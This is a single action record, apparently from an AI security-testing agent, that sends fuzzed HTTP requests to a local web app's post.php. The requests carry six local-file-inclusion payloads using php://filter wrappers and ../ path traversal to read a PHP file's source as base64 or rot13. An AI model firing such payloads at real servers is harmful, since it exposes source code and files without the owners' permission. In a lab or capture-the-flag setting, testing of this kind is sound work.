# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":800,"max-requests":6,"regexp-match":"Post not found|[A-Za-z0-9+/]{30,}","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php","php://filter/read=convert.base64-encode/resource=ScriptKiddie.php","php://filter/read=convert.base64-encode/resource=../ScriptKiddie.php","php://filter/read=convert.base64-encode/resource=../../ScriptKiddie.php","php://filter/resource=posts/ScriptKiddie.php","php://filter/read=string.rot13/resource=posts/ScriptKiddie.php"]}},"identifier":"lfi_filter_known_file_calibrate"}
```

